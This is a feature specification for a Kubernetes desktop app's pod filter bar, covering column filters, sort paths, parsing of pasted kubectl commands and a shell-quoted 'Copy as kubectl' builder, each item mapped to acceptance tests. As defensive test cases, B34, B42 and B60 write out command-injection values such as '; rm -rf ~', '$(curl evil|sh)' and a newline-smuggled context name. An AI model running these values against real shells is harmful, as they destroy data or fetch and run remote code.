# cs-06b-1-filter-kubectl — Feature description

- Surfaces: **UI only** (Tauri webview, Zone C — `ui/src/**`). **No IPC change**: no new command/event, no `bindings.ts` change, no Rust change, no capability (clipboard = web `navigator.clipboard.writeText` on a user gesture). No `k8x` CLI behaviour change.
- Depends on: **CS-06** (live table + filter slice 1 — frozen grammar this change extends), **CS-18a** (activity model + context/namespace pin), **CS-15** (PodsTable actions column) — all on the base branch `ai/cc/p1-integration` (design.md header).
- Source of truth:
  - `openspec/changes/cs-06b-1-filter-kubectl/proposal.md`, `design.md` (**frozen interfaces**), `tasks.md`, `specs/filter-kubectl/spec.md` (delta).
  - `docs/vi/design/ui-shell.md` **v1.0 APPROVED** — §3 (activity pin), §5.1 (route), §5.3 (filter bar), §6.1 (C8 "Copy as kubectl"), §6.3 (keybindings), §7 (state matrix), §9 (untrusted content), §13.12 (route params `?ns=&l=&fs=&sort=`), **§15 (CS-06b-1 update — planner, 2026-11-12)**.
  - `docs/vi/design/ipc-contract.md` — §6.3 (`resource_watch_pods` frozen, reused unchanged), §8 (security rules). No new IPC surface is introduced or referenced beyond these.
  - Committed acceptance tests — commit `cf9cb96` `test(cs-06b-1): filter grammar v2 … [red]` (+ docs follow-up `adc2d8d`): `ui/src/lib/filter/columns.test.ts` (12), `sort.test.ts` (7), `parse.kubectl.test.ts` (18), `kubectl.test.ts` (8), `route.test.ts` (6), `ui/src/components/FilterBar.kubectl.test.tsx` (9), `ui/src/App.kubectl.test.tsx` (4) — **64 new tests** (54 red / 10 green guards at `[red]`, tasks.md table verified against the files). Plus the planner-superseded `ui/src/lib/filter/parse.test.ts` (23, one list element changed: `--sort-by=.metadata.name` → `--watch`; design.md §Superseded tests). **The frozen interfaces in design.md and these tests are immutable — this doc contradicts neither.**
  - Architect rulings (Claude, design-review round) on design.md §Open questions Q1–Q10 — **treated as decided**, recorded in §9.1 and honoured in the B-items below.
  - Visual reference: `docs/vi/design/k8x-ui-demo.html` (draft — ui-shell §1 precedence: approved docs win on conflict). Per-change UI details: `ui-ux.md` (same directory).

## 1. Goal

After this change the pods filter bar speaks **kubectl slice 2a**: the user can filter already-loaded rows by column (`restarts>3`, `status:CrashLoopBackOff`, `age<10m`, `ready!=n/n` — things kubectl needs `grep`/`jq` for), sort them with `--sort-by=<whitelisted JSONPath>`, accept `-o wide` as a no-op, **paste a whole `kubectl get pods …` command** from a runbook/chat and have its filter part extracted (text parse only — never executed, credential/connection flags dropped by name with a visible notice), and **"Copy as kubectl"** the applied server-side filter back to the clipboard as a shell-safe command pinned to the activity's context. A pure route codec (`?ns=&l=&fs=&sort=&o=&q=`) round-trips any typed filter for future history/deep links (not wired yet).

## 2. Users & entry points

- **Who:** cluster operators / developers using the k8x desktop app (UXR-29 #1/#3/#7, P0 — user-habits.md via ui-shell §12). Downstream: UI developers via mock mode (`pnpm -C ui dev`, no Tauri, no network).
- **UI entry points (all inside the existing CS-06 pods view — no new activity/view):**
  - **FilterBar** (`ui/src/components/FilterBar.tsx`, `filter-input`): type a column filter / `--sort-by` / `-o wide`, or paste `kubectl|kubecolor|oc get …` / `k get …`, then `Enter`. `Esc` clears. `/` (with `pods-view` focused) focuses the input — unchanged CS-06 bindings (ui-shell §6.3 `table.filter` / `table.filter.clear`).
  - **`copy-kubectl` button** ("Copy as kubectl", FilterBar row): visible whenever the live activity provides a `kubectlTarget` (context + namespace pin); click writes the command to the clipboard and reports via `copy-kubectl-status`.
  - **`filter-ignored` notice** (`role="status"`): appears under the input when the applied filter came from a paste that dropped flags — names only.
- **IPC entry points:** none new. The existing frozen `resource_watch_pods` / `resource_unwatch` / `watch-batch` (ipc-contract §6.3/§6.4) are reused; a paste resubscribes through the CS-06 path, always on the activity's pinned `clusterId` (design.md §App wiring).
- **Dev/e2e entry points:** mock mode (fixtures `MOCK_PODS`, context `prod-eu-west` / ns `checkout`); kind fixture cluster only (`just kind-up`, `./.tmp/kubeconfig`) for EVD-cs-06b-1-2.

## 3. Behaviour (numbered, testable)

Every acceptance test maps to ≥1 B-item (§3.1 index — all 64 new tests + the superseded one); every B-item maps to a test or an evidence item (`EVD-cs-06b-1-1…3` — design.md §Evidence plan). Spec-delta coverage (`specs/filter-kubectl/spec.md`): *Column filters* → B1–B12, B20–B22, B61 · *Sort and output flags* → B13–B19, B23–B26, B62 · *Paste a kubectl get command* → B29–B36, B52–B54, B63 · *Copy as kubectl* → B37–B44, B51, B56–B60, B64 · *Filter route codec* → B45–B50.

### Column filters — `ui/src/lib/filter/columns.ts` (pure; design.md §Column filters)

- **B1.** `parseDuration` parses one or more `<1–9 digits><s|m|h|d>` groups to seconds: `45s`→45, `10m`→600, `1h30m`→5400, `2d`→172800, `1d2h3m4s`→93784. Hand-written scan — no regex built from user input. → test: `columns.test.ts::parses unit groups to seconds`
- **B2.** `parseDuration` rejects empty, unit-less (`10`), bare unit (`m`), unknown unit (`10x`), signed (`-5m`), fractional (`1.5h`), spaced (`10 m`, `1h 2m`) and >9-digit runs (`1234567890s`); `MAX_DURATION_LENGTH` = 32 and a 34-char input → `null`. → test: `columns.test.ts::rejects malformed, unit-less, signed and oversized input`
- **B3.** `parseColumnTerm` recognises a term whose leading `[A-Za-z]+` run (case-sensitive) is a known column — `status name namespace ready restarts node ip age` (`COLUMN_NAMES`), alias `ns`→`namespace` — immediately followed by an operator (`>= <= != : = > <`, longest match first). The value keeps everything after the operator (`name=a=b` → value `a=b`); `!` prefix is carried as `negate`. → test: `columns.test.ts::recognises known columns, the ns alias and every operator`
- **B4.** Unknown names with `:`/`=`/`!=` (`nginx:1.25`, `app=web`, `10.0.0.1:8080`) are **not** column terms — they stay free-text terms exactly as CS-06 (back-compat). → tests: `columns.test.ts::unknown names with : = != are not column terms (stay free text)`, `parse.kubectl.test.ts::unknown names with : or = stay free text (back-compat)`
- **B5.** Column errors name the problem: unknown column + `> < >= <=` (`restart>3`) names the typed name **and** lists the valid columns (a typo must not silently hide every row — design.md §Behaviour changes 3); wrong operator for the column type (`status>3`, `age:10m`, `ready>1/1`) names the column/operator; malformed values (`restarts>abc`, `age<10x`, `ready=abc`) name the column; empty value (`status:`) names the column; value > `MAX_COLUMN_VALUE_LENGTH` (253) errors containing `253`. → test: `columns.test.ts::errors name the problem`
- **B6.** `columnTermLabel` = `[!]<canonical column><op><value>` — alias canonicalised (`ns:web` → `namespace:web`), negation kept (`!status:Running`). → test: `columns.test.ts::labels use the canonical column name and keep the negation`
- **B7.** `restarts` compares **numerically** with every operator; value = 1–9 ASCII digits; `:` ≡ `=`. On the fixtures: `restarts>3` and `restarts>=5` → the 7- and 5-restart pods; `restarts:7` → the 7-restart pod; `restarts<1` → the 8 zero-restart pods; `restarts!=0` → the two nonzero pods. → test: `columns.test.ts::restarts compares numerically`
- **B8.** String columns (`status name namespace node ip`): **`:` = case-insensitive substring (contains), `=` = case-insensitive exact equal, `!=` = not equal** (architect ruling Q1); `> < >= <=` are errors (B5). `status:crash` matches `CrashLoopBackOff`; `status=running` matches only full `Running`; `status=Runn` matches nothing. → test: `columns.test.ts::string columns: ':' substring, '=' exact, '!=' not-exact — all case-insensitive`
- **B9.** `null` cells (node/ip) behave as `""`: `node:eu-1b` matches only rows with a node; `node!=node-eu-1a-1` **includes** the node-less canary. → test: `columns.test.ts::null node / ip behave as empty strings`
- **B10.** `ready` accepts `n/n` (literal shorthand: numerator === denominator, i.e. all containers ready) or an exact `<int>/<int>` fraction; only `: = !=` (`:` ≡ `=`); a row whose `ready` cell is not `<int>/<int>` never matches (before `!`). `ready!=n/n` keeps exactly the not-fully-ready pods; `ready:1/2` matches the 1/2 pod. → test: `columns.test.ts::ready: n/n means all containers ready; exact fractions too`
- **B11.** `age` compares a duration (B1/B2) against the row's **live** `ageSecs` with `> < >= <=` only; `null` age never matches (before `!`) — so `!age<10m` **includes** the unknown-age row. → test: `columns.test.ts::age compares durations against ageSecs; null age never matches`
- **B12.** `!` negates the whole term after the cell comparison; column terms AND with text/regex terms through `applyLocalFilter` (the `kind:"column"` branch is already wired in `apply.ts` at `[red]`). `restarts>3 payments` → only the payments pod with >3 restarts. → test: `columns.test.ts::negation composes and column terms AND with text terms`

### Sort — `ui/src/lib/filter/sort.ts` (pure; design.md §Sort)

- **B13.** `parseSortPath` accepts only the `SORT_PATHS` whitelist — `.metadata.name`, `.metadata.namespace`, `.metadata.creationTimestamp`, `.status.containerStatuses[0].restartCount`, `.spec.nodeName`, `.status.podIP` — in kubectl's relaxed spellings (trim, strip one surrounding `{…}`, prepend `.`). **`.status.containerStatuses[0].restartCount` maps to the `restarts` column, which is the SUM over all containers** (`crates/k8x-kube/src/resources.rs` `pod_row`) — an **approximation** of kubectl's first-container path, exact for single-container pods (architect ruling Q2). The UI labels this approximation on the sort chip's tooltip (ui-ux.md §4 S1; copy in §6; evidence EVD-cs-06b-1-1). No JSONPath is ever evaluated. → test: `sort.test.ts::accepts the whitelisted paths in kubectl's relaxed spellings`
- **B14.** Anything outside the whitelist (`.status.phase`, `.metadata.labels.app`, `""`, `{}`, `.metadata.name}`, `$(id)`, raw length > `MAX_SORT_PATH_LENGTH` = 256) → error whose message lists every supported path (contains `.metadata.creationTimestamp`). → test: `sort.test.ts::rejects anything outside the whitelist, naming the supported paths`
- **B15.** `sortRows` by name: ascending **UTF-16 code-unit** order (not localeCompare — deterministic, same as Go string sort). → test: `sortRows › name: code-unit ascending`
- **B16.** By restarts: numeric ascending (9 before 10, not lexicographic); ties broken by (namespace, name). → test: `sortRows › restarts: numeric, ties by (namespace, name)`
- **B17.** By `.metadata.creationTimestamp`: **oldest first** = larger `ageSecs` first; `null` age last. → test: `sortRows › creationTimestamp: oldest first (largest age), unknown age last`
- **B18.** By ip/node: string code-unit order; `null` cells last; ties by name. → test: `sortRows › ip / node: string order, null cells last (ties by name)`
- **B19.** By namespace: tie-break by name; `sortRows` **never mutates** the input and returns a copy; `sort` null/undefined → a copy in input order (store order). → test: `sortRows › namespace sort tie-breaks by name; never mutates; null sort keeps order`

### Grammar v2 — typed mode (`ui/src/lib/filter/parse.ts`; design.md §Grammar v2)

- **B20.** A known-column term parses into `{kind:"column", column, op, value, negate}` with the canonical name (`ns:web` → `namespace`), in input order, AND-ed; quoted values keep spaces (`status:"Crash Loop"` → value `Crash Loop`). Column terms are **local**: `hasServerPart` stays false (no resubscribe). → test: `parse.kubectl.test.ts::parse into column terms (local) with canonical names`
- **B21.** Column chips are `local` with canonical labels (`restarts>=2`, `!status:Running`, `namespace:web`). → test: `parse.kubectl.test.ts::chips are local with canonical labels`
- **B22.** Column errors span the whole offending token: `api restart>3` → `[4,13)`, message lists the valid columns; `status>3` → start 0; `age:10m` names `age`. → test: `parse.kubectl.test.ts::column errors point at the token`
- **B23.** `--sort-by SORT` / `--sort-by=SORT` (value = inline after `=` or the next token) goes through `parseSortPath` (B13/B14) and sets `ast.sort`; it is **local** (`hasServerPart` false). Both spellings and `{…}` normalisation work mid-filter (`nginx --sort-by=metadata.creationTimestamp`). → test: `parse.kubectl.test.ts::--sort-by in both spellings, normalised`
- **B24.** `--sort-by` errors name `--sort-by`: unsupported path → message contains `--sort-by` and the supported paths, spanning the flag token (and its value token) — `nginx --sort-by=.status.phase` → start 6; missing value (`--sort-by` alone) and repeated `--sort-by` are errors. → test: `parse.kubectl.test.ts::--sort-by errors: unsupported path, missing value, repeated`
- **B25.** `-o wide` in every kubectl spelling (`-o wide`, `-o=wide`, `-owide`, `--output wide`, `--output=wide`) → `ast.output = "wide"`; repeating is idempotent. **`-o wide` is a no-op kept in the AST** (Node/IP are already default columns) so it round-trips (architect ruling Q5). Any other value (`-o yaml`) → error containing `-o` and `wide`, spanning the flag token, **never echoing the bad value**; missing value → error naming `-o`/`--output` and `wide`. → test: `parse.kubectl.test.ts::-o wide in every kubectl spelling; other formats are errors`
- **B26.** Chip order = scope → `-l` → `--field-selector` → terms (input order) → `{key:"sort", label:"--sort-by=<canonical path>", source:"local"}` → `{key:"output", label:"-o wide", source:"local"}`. `ignored` never produces chips. → test: `parse.kubectl.test.ts::sort and output chips are local, after the terms`
- **B27.** Typed `-L` / `--label-columns` / `--show-labels` / `-w` / `--watch` / bare `-o` / anything else still produce the CS-06 "unsupported flag" error **naming the flag only** (text before `=` — never its value); the message may point to CS-06b-2 for labels. The superseded CS-06 test now checks `["--watch", "-L", "-o", "--show-labels", "-w"]` at col 7 (`--sort-by=.metadata.name` was removed from that list — it is supported now; design.md §Superseded tests, planner-edited, implementer must not touch). → tests: `parse.kubectl.test.ts::-L / --show-labels / -w stay unsupported when typed (CS-06b-2)`, `parse.test.ts::unsupported kubectl flags name the flag (CS-06b scope)` (superseded)
- **B28.** Caps are checked **first**: `input.length > MAX_FILTER_INPUT_LENGTH` (8192) → error spanning `[8192, input.length)`, message contains `8192`; after tokenizing, `tokens.length > MAX_FILTER_TOKENS` (128) → error from `tokens[128].start` to `input.length`, message contains `128`. Exactly 128 tokens parse fine. → test: `parse.kubectl.test.ts::rejects input over MAX_FILTER_INPUT_LENGTH and over MAX_FILTER_TOKENS`

### Paste mode — `kubectl get …` (text parse only, **never executed**; design.md §Paste mode)

- **B29.** A full command's filter part is extracted: `kubectl get pods -n web -l app=api --field-selector status.phase=Running --sort-by=.metadata.name -o wide` → scope `web`, labelSelector `app=api`, fieldSelector `status.phase=Running`, sort `.metadata.name`, output `wide` — and nothing else (no local terms are ever produced in paste mode). → test: `parse.kubectl.test.ts::extracts the filter part of a full command`
- **B30.** Trigger (architect ruling Q7): `tokens[0] ∈ {kubectl, kubecolor, oc}` with ≥1 more token, or `tokens[0] === "k" && tokens[1] === "get"`. Supported flags work anywhere (`kubectl -n web get pods`), all four prefixes work (`k get po -A` → all-namespaces; `oc get pod -n x`; `kubecolor get pods -l a=b`), and lone `\` line-continuation tokens are skipped. → test: `parse.kubectl.test.ts::accepts kubectl / kubecolor / oc / k get, flags anywhere, line continuations`
- **B31.** A **single** pod name becomes the server-side field requirement `metadata.name=<NAME>` (architect ruling Q8), appended **after** explicit `--field-selector` parts (`… --field-selector status.phase=Running` + `api-0` → `status.phase=Running,metadata.name=api-0`); `pod/api-0` form works; at most one name total; the name must be a DNS-1123 subdomain ≤ 253. → tests: `parse.kubectl.test.ts::a single pod name becomes metadata.name in the field selector`, `::only \`get\` on pods is accepted` (name errors)
- **B32.** Watch/output/connection/credential flags are **dropped by NAME**: `ignored` = flag names as typed, de-duplicated, input order, set only when non-empty. `-w --context prod-secret-ctx --token=s3cr3t-TOKEN --kubeconfig /home/u/.kube/config --show-labels -L app -o yaml -A` → `ignored = ["-w","--context","--token","--kubeconfig","--show-labels","-L","-o"]`, scope stays `-A`, `output` absent, chips = `["-A"]` only. **Flag VALUES never enter the AST, chips, errors, route or Copy-as-kubectl** (the serialized AST+chips contain none of `s3cr3t`, `prod-secret-ctx`, `.kube`, `yaml`). `-o`/`--output` with a value ≠ `wide` (any form, incl. `-oyaml`) is ignored as `-o`/`--output` with the value dropped. Ignored-with-value flags consume their value (inline `=v` or next token; a missing value is not an error): `-L --label-columns --context --cluster --user --kubeconfig --token --server -s --as --as-group --as-uid --username --password --certificate-authority --client-certificate --client-key --tls-server-name --request-timeout --chunk-size --template -v --v`; ignored-no-value: `-w --watch --watch-only --no-headers --show-labels --show-kind --ignore-not-found --show-managed-fields --insecure-skip-tls-verify` (inline `=value` dropped too). `--context`/`--kubeconfig`/`--server` etc. are **never honoured** — the view stays on the activity pin (UXR-1, DECISIONS #29). → test: `parse.kubectl.test.ts::drops watch/output/credential flags by NAME — values never kept`
- **B33.** Only `get` on pods is accepted: first positional must be `get` (`describe`/`delete` → error containing `get`); second must be `pods|pod|po` or `<that>/<NAME>` (`deploy`, `pods,svc` → error containing `pods`, e.g. ``this view shows pods — `kubectl get <kind>` lands with CS-13a``; missing → error containing `pods`); further positionals are pod names (two names → error containing `name`; `Bad_Name` → error containing `name`). → test: `parse.kubectl.test.ts::only \`get\` on pods is accepted`
- **B34.** **Shell syntax is rejected, never truncated or interpreted** (architect ruling Q4): pre-scan before any other paste rule — the first token containing `|` `;` `&` `<` `>` `` ` `` or `$(` → error at that token with the exact message ``shell syntax `<char>` is not supported — k8x never runs commands; paste only the `kubectl get …` part``. `kubectl get pods -A | grep Crash` → error at offset 20 containing `|`; `; rm -rf ~`, `&& echo x`, `$(whoami)`, `` `id` ``, `> out.txt` all fail. Nothing is applied. → test: `parse.kubectl.test.ts::shell syntax is rejected at its position, never interpreted`
- **B35.** Any other flag in a paste → error ``unsupported flag `<name>` in pasted command`` — name = text before `=`; **the pasted value is never echoed** (`--frobnicate=SECRETVAL` → message contains `--frobnicate`, not `SECRETVAL`). → test: `parse.kubectl.test.ts::unknown flags error by name only — a pasted value is never echoed`
- **B36.** Bare words that merely look like prefixes stay text outside paste mode (ruling Q7): `kubectl` alone, `k nginx`, `oc` alone → text terms (CS-06 behaviour). → test: `parse.kubectl.test.ts::bare words that merely look like prefixes stay text outside paste mode`

### Copy as kubectl — `ui/src/lib/filter/kubectl.ts` (pure builder; design.md §Copy as kubectl)

- **B37.** `shellQuote` (POSIX `sh` only — architect ruling Q3; a PowerShell variant is a CS-07 setting, out of scope): a non-empty string made only of `[A-Za-z0-9_./:=,@%+-]` stays bare; anything else (incl. `""`) is wrapped in `'…'` with each `'` written as `'\''`. Hostile input is quoted, never interpreted (`$(rm -rf ~)` → `'$(rm -rf ~)'`). → test: `kubectl.test.ts::leaves safe tokens bare and single-quotes everything else`
- **B38.** Empty filter → `kubectl get pods --context <pinned ctx> -n <pinned ns>` — **`--context <pin>` is always included** (ruling Q3; the command never depends on the user's `current-context`, DECISIONS #29). → test: `kubectl.test.ts::empty filter → pinned context and namespace`
- **B39.** Pin `"*"` → `-A`; `ast.scope` **wins** over `target.namespace` (`-n web` scope → `-n web`; `{kind:"all"}` → `-A`). → test: `kubectl.test.ts::all-namespaces pin and explicit scope`
- **B40.** Fixed order, single spaces: `kubectl get pods --context <ctx> (-n <ns> | -A) [-l <sel>] [--field-selector <fs>] [--sort-by=<path>] [-o wide]`; every value through `shellQuote` (set-based selectors and the `[0]` sort path get quoted; `.metadata.name` stays bare). → test: `kubectl.test.ts::selectors, sort and -o wide in fixed order, quoted when needed`
- **B41.** Local conditions (text/regex/column terms) have no kubectl form: they are **not emitted**; their chip labels are returned in `omitted` (input order) — `nginx`, `!/^old/`, `restarts>3`. → test: `kubectl.test.ts::local conditions are omitted and reported by their chip labels`
- **B42.** Hostile values — including the **context name** (kubeconfig-sourced, untrusted) — are quoted, never interpreted: context `ctx; rm -rf ~` + fieldSelector `metadata.name=$(curl evil|sh)` → `kubectl get pods --context 'ctx; rm -rf ~' -n checkout --field-selector 'metadata.name=$(curl evil|sh)'`. → test: `kubectl.test.ts::hostile values are quoted, never interpreted`
- **B43.** Any emitted value containing a control character (U+0000–U+001F, U+007F — a newline would run a second command on paste), or an empty context → `ok:false`; the message **never echoes the value**. → test: `kubectl.test.ts::refuses control characters and an empty context`
- **B44.** `ast.ignored` (paste-mode dropped flags) is **never emitted** — a command built from an AST with `ignored:["--token","--context","-w"]` is identical to the empty-filter command. → test: `kubectl.test.ts::paste-mode ignored flags are never emitted`

### Route codec — `ui/src/lib/filter/route.ts` (pure; **not wired** into history/deep links in this change; design.md §Route codec)

- **B45.** `ROUTE_PARAMS` = `["ns","l","fs","sort","o","q"]` (fixed order — architect ruling Q6 adds `o` and `q` to the CS-06 `?ns=&l=&fs=&sort=` of ui-shell §13.12); each param omitted when absent; `EMPTY_FILTER` → `""`. → test: `route.test.ts::empty filter encodes to an empty query; param order is fixed`
- **B46.** Encoding uses `URLSearchParams`: `ns=web&l=app%3Dweb&fs=status.phase%3DRunning&sort=.metadata.name&o=wide`; **`-A` encodes as `ns=*`** (ruling Q6, matches `ALL_NAMESPACES` in `ui/src/lib/shell/activity.ts`). → test: `route.test.ts::encodes server parts, sort and output with URLSearchParams`
- **B47.** Local terms go to `q` as filter text: chip labels joined by one space, a label containing whitespace wrapped in `'…'` (or `"…"` when it contains `'`) — text `node eu` + column `restarts>3` → `q` decodes to `'node eu' restarts>3`. **`ignored` is never encoded** (no `token` substring in the query). → test: `route.test.ts::local terms go to q as filter text; ignored flags are never encoded`
- **B48.** Round trip: every non-paste `parseFilter` AST survives `routeToFilter(toRouteQuery(ast))` with `toEqual`, and `parseFilter(decoded.text)` re-parses to the same AST (7 representative inputs incl. set-based selectors, regex, column terms, sort, `-o wide`, `-A`). → test: `route.test.ts::round-trips every non-paste filter`
- **B49.** Decode tolerates a leading `?`, ignores unknown params, and `""` → `EMPTY_FILTER`. Decoding **never connects or navigates** — it only yields filter text + AST. → test: `route.test.ts::accepts a leading '?', ignores unknown params, '' is the empty filter`
- **B50.** Decode treats the query as **untrusted** (deep link): > `MAX_ROUTE_QUERY_LENGTH` (8192) → error containing `8192`; a known param given twice → error naming it (`ns`); rebuilt filter text `(-n NS | -A) [-l 'L'] [--field-selector 'FS'] [--sort-by=S] [-o O] Q` goes through `parseFilter` and its error message is returned as is (`ns=Bad_NS` → contains `namespace`; `sort=.status.phase` → contains `--sort-by`; `o=yaml` → contains `wide`); `q` must parse (alone) to **local terms only** — a flag/server part smuggled into `q` (`-l app=web`, `--sort-by=…`) → error mentioning `q`; a value containing both quote kinds → error (design.md §Route codec; no dedicated assertion — §9.3 note). → test: `route.test.ts::rejects duplicates, oversize, smuggled flags in q and invalid values`

### Clipboard — `ui/src/lib/clipboard.ts` (design.md §Clipboard)

- **B51.** `copyText(text)` wraps `navigator.clipboard.writeText`: resolves when written; **rejects (never throws synchronously)** when the API is missing or the write is refused; **never logs the text**. Web API on a click (user gesture) — no Tauri plugin, no capability (Zone A untouched). Real webview behaviour is manual evidence. → evidence: **EVD-cs-06b-1-2** (real Tauri webview clipboard); exercised through a mocked `navigator.clipboard` in `FilterBar.kubectl.test.tsx` (B57–B60)

### FilterBar v2 — `ui/src/components/FilterBar.tsx` (additive; design.md §FilterBar v2)

- **B52.** Paste = type + `Enter` (no special paste handler): entering `kubectl get pods -n web -l app=api -w` fires `onApply` exactly once with the parsed AST (scope `web`, selector `app=api`, `ignored:["-w"]`). → test: `FilterBar.kubectl.test.tsx::applies a pasted kubectl command (paste = type + Enter)`
- **B53.** `filter-ignored` (`role="status"`) shows when the **applied** AST has `ignored`: exact text `Ignored from pasted command: <names joined ", ">` — **names only, never values** (`-w`, `--context`, `--token` shown; `prod-secret-ctx`, `s3cr3t` never). → test: `FilterBar.kubectl.test.tsx::shows which pasted flags were ignored — names only, never values`
- **B54.** A typed filter (`-n web nginx`) shows **no** ignored notice. → test: `FilterBar.kubectl.test.tsx::no ignored notice for a typed filter`
- **B55.** Column and sort chips render as `local` chips in the applied-filter chip row (`restarts>3`, `--sort-by=.metadata.name`). → test: `FilterBar.kubectl.test.tsx::column and sort chips are local`
- **B56.** `copy-kubectl` is a real `<button type="button">Copy as kubectl</button>`, rendered **only when `kubectlTarget` is non-null**; without a target there is no button. → test: `FilterBar.kubectl.test.tsx::no Copy-as-kubectl button without a target`
- **B57.** Click → parse `appliedText` (`""`/unparseable → `EMPTY_FILTER`) → `toKubectl(ast, kubectlTarget)` → ok: `await copyText(command)` → `copy-kubectl-status` (`role="status"`) text contains `Copied`, plus `Not included (local only): <omitted joined ", ">` when `omitted` is non-empty. `-l app=web restarts>3` on pin `prod-eu-west`/`checkout` writes exactly `kubectl get pods --context prod-eu-west -n checkout -l app=web` and the status names `restarts>3`. Never throws. → test: `FilterBar.kubectl.test.tsx::Copy as kubectl writes the command and reports omitted local conditions`
- **B58.** Works with no filter applied (pinned scope only): `""` + pin `kind-k8x-test`/`"*"` → writes `kubectl get pods --context kind-k8x-test -A`. → test: `FilterBar.kubectl.test.tsx::works with no filter applied (pinned scope only)`
- **B59.** A refused clipboard write is **reported, not thrown**: status contains `failed` (e.g. `Copy failed — clipboard unavailable`). → test: `FilterBar.kubectl.test.tsx::a refused clipboard write is reported, not thrown`
- **B60.** A builder error (e.g. context `ctx\nrm -rf ~`) → status shows the builder message (non-empty), **`copyText` is NOT called** — an unsafe context never reaches the clipboard. → test: `FilterBar.kubectl.test.tsx::an unsafe context never reaches the clipboard`

### App wiring — `ui/src/App.tsx` (design.md §App wiring; only `sortRows` + `kubectlTarget`)

- **B61.** A column filter is **local**: applying `restarts>3` hides the 0-restart row, keeps the 7- and 5-restart rows, and creates **no new subscription** (`subs` stays 1). → test: `App.kubectl.test.tsx::column filter is local: hides rows without resubscribing`
- **B62.** `--sort-by` reorders rows **locally** without resubscribing: store order (namespace, name) → `--sort-by=.status.containerStatuses[0].restartCount` reorders to 0, 5, 7 restarts; `subs` stays 1. → test: `App.kubectl.test.tsx::--sort-by reorders rows locally without resubscribing`
- **B63.** A pasted command **resubscribes through the CS-06 path** with its server part, always on the activity pin: `kubectl get pods -n web -l app=api -w --context other-ctx` → old subscription unwatched, new args exactly `{clusterId:"prod-eu-west", namespace:"web", allNamespaces:false, labelSelector:"app=api", allowLarge:false}` (the pasted `--context` is never honoured); the notice names `--context` but never `other-ctx`. → test: `App.kubectl.test.tsx::a pasted kubectl command resubscribes with its server part and notes ignored flags`
- **B64.** "Copy as kubectl" uses the **live activity's** pin: `kubectlTarget = {context: liveActivity.clusterId, namespace: liveActivity.namespace}`; with `-l app=web restarts>3` applied it writes `kubectl get pods --context prod-eu-west -n checkout -l app=web` and the status names `restarts>3`. → test: `App.kubectl.test.tsx::Copy as kubectl uses the live activity's context and namespace`

### Invariants (CS-06 compatibility + persistence)

- **B65.** Every CS-06 input keeps its CS-06 result except design.md §Behaviour changes 1–5. `sort`, `output`, `ignored` are **absent** (not `null`, not `[]`) at their default so every CS-06 AST keeps its exact shape (frozen `parse.test.ts` compares whole ASTs with `toEqual`); `EMPTY_FILTER` and `hasServerPart` are unchanged (sort/output/columns are local); `serverKey`/`buildArgs` are unchanged → column/sort/output/ignored never resubscribe. All 287 old UI tests stay green **without modification** (tasks.md old-test sweep: no old filter string falls into §Behaviour changes 2–5). → tests: kept-green suite — `parse.test.ts` (23, incl. the superseded list), `apply.test.ts`, `regex*.test.ts`, `FilterBar.test.tsx` (5), `App.live.test.tsx` (12), `liveStore.test.ts`, `PodsTable*.test.tsx`, `App.test.tsx`, shell tests (full list: tasks.md READ-ONLY; behaviour catalog: cs-06-live-table/feature.md B38–B91)
- **B66.** `appliedText` is **not normalized** in CS-06b-1 (architect ruling Q9): the raw pasted text (which may contain `--token=…`) lives only in the session's React state and is re-displayed in the input (the user pasted it themselves); the `filter-ignored` notice is rebuilt from it on every render. It is **never persisted, logged or sent anywhere**. **Frozen invariant for CS-06b-2/CS-07/CS-16:** anything persisted or shared (named views, history, deep links, settings) must serialize via `toRouteQuery(ast)` — **never `appliedText`** — so dropped-flag values can never reach disk (design.md §Mini threat model). → tests: `FilterBar.kubectl.test.tsx::shows which pasted flags were ignored — names only, never values` (notice rebuilt from `appliedText`), `parse.kubectl.test.ts::drops watch/output/credential flags by NAME — values never kept` + `route.test.ts::local terms go to q as filter text; ignored flags are never encoded` + `kubectl.test.ts::paste-mode ignored flags are never emitted` (no serializable output carries values); no-persistence: evidence **EVD-cs-06b-1-3** (`just guard` — no storage/persistence code in the change)

### 3.1 Acceptance-test → B-item index (all 64 new tests + 1 superseded, commit `cf9cb96`)

| # | Test (file::name) | B-item(s) |
|---|---|---|
| 1 | `columns.test.ts::parses unit groups to seconds` | B1 |
| 2 | `columns.test.ts::rejects malformed, unit-less, signed and oversized input` | B2 |
| 3 | `columns.test.ts::recognises known columns, the ns alias and every operator` | B3 |
| 4 | `columns.test.ts::unknown names with : = != are not column terms (stay free text)` | B4 |
| 5 | `columns.test.ts::errors name the problem` | B5 |
| 6 | `columns.test.ts::labels use the canonical column name and keep the negation` | B6 |
| 7 | `columns.test.ts::restarts compares numerically` | B7 |
| 8 | `columns.test.ts::string columns: ':' substring, '=' exact, '!=' not-exact — all case-insensitive` | B8 |
| 9 | `columns.test.ts::null node / ip behave as empty strings` | B9 |
| 10 | `columns.test.ts::ready: n/n means all containers ready; exact fractions too` | B10 |
| 11 | `columns.test.ts::age compares durations against ageSecs; null age never matches` | B11 |
| 12 | `columns.test.ts::negation composes and column terms AND with text terms` | B12 |
| 13 | `sort.test.ts::accepts the whitelisted paths in kubectl's relaxed spellings` | B13 |
| 14 | `sort.test.ts::rejects anything outside the whitelist, naming the supported paths` | B14 |
| 15 | `sort.test.ts::name: code-unit ascending` | B15 |
| 16 | `sort.test.ts::restarts: numeric, ties by (namespace, name)` | B16 |
| 17 | `sort.test.ts::creationTimestamp: oldest first (largest age), unknown age last` | B17 |
| 18 | `sort.test.ts::ip / node: string order, null cells last (ties by name)` | B18 |
| 19 | `sort.test.ts::namespace sort tie-breaks by name; never mutates; null sort keeps order` | B19 |
| 20 | `parse.kubectl.test.ts::parse into column terms (local) with canonical names` | B20 |
| 21 | `parse.kubectl.test.ts::chips are local with canonical labels` | B21 |
| 22 | `parse.kubectl.test.ts::unknown names with : or = stay free text (back-compat)` | B4 |
| 23 | `parse.kubectl.test.ts::column errors point at the token` | B22 |
| 24 | `parse.kubectl.test.ts::--sort-by in both spellings, normalised` | B23 |
| 25 | `parse.kubectl.test.ts::--sort-by errors: unsupported path, missing value, repeated` | B24 |
| 26 | `parse.kubectl.test.ts::-o wide in every kubectl spelling; other formats are errors` | B25 |
| 27 | `parse.kubectl.test.ts::sort and output chips are local, after the terms` | B26 |
| 28 | `parse.kubectl.test.ts::-L / --show-labels / -w stay unsupported when typed (CS-06b-2)` | B27 |
| 29 | `parse.kubectl.test.ts::rejects input over MAX_FILTER_INPUT_LENGTH and over MAX_FILTER_TOKENS` | B28 |
| 30 | `parse.kubectl.test.ts::extracts the filter part of a full command` | B29 |
